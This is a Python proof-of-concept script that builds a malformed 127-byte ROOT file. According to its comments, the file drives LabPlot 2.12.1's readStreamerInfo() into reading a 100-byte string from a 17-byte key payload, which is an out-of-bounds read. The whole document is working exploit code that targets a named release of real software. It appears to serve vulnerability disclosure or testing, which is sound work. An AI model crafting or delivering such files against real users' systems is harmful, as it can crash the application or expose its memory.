#!/usr/bin/env python3
# Minimal ROOT file that reaches ROOTData::readStreamerInfo() in LabPlot 2.12.1
# and then calls String() with a TString length (100) longer than the key payload (17 bytes).
import struct, sys

def be(fmt, *v): return struct.pack(">" + fmt, *v)

out = bytearray(b"\x00" * 64)
out[0:4] = b"root"
out[4:8] = be("i", 1000000)      # fileVersion (>=1000000 -> endpos is 8 bytes)
out[8:12] = be("i", 64)          # position of first key
out[12:20] = be("q", 127)        # endpos
out[33:37] = be("i", 0)          # compression = 0

payload = bytearray()
payload += be("I", 0x4000000E)   # Version(): count with the 0x40000000 flag
payload += be("h", 1)            #   version short
payload += be("I", 2)            # SkipObject(): Version() (2-byte form, reads 4)
payload += b"\x00" * 6           #   rest of the TObject header
payload += bytes([100])          # String(): TString length = 100, but payload ends here
assert len(payload) == 17

cname, name, title = b"TList", b"StreamerInfo", b""
lkey = 26 + (1 + len(cname)) + (1 + len(name)) + (1 + len(title))  # 46
key = bytearray()
key += be("i", lkey + len(payload))   # lcdata
key += be("h", 1000)                  # TKey version (<=1000: 4-byte seek)
key += be("I", len(payload))          # ldata
key += b"\x00" * 4                    # date
key += be("H", lkey)                  # lkey
key += be("h", 1)                     # cycle
key += b"\x00" * 4                    # seek skipped
key += be("i", 0)                     # pseek
key += bytes([len(cname)]) + cname
key += bytes([len(name)]) + name
key += bytes([len(title)]) + title
assert len(key) == lkey, (len(key), lkey)
out += key + payload
assert len(out) == 127, len(out)

open(sys.argv[1] if len(sys.argv) > 1 else "poc_oob.root", "wb").write(out)
print("wrote", len(out), "bytes")
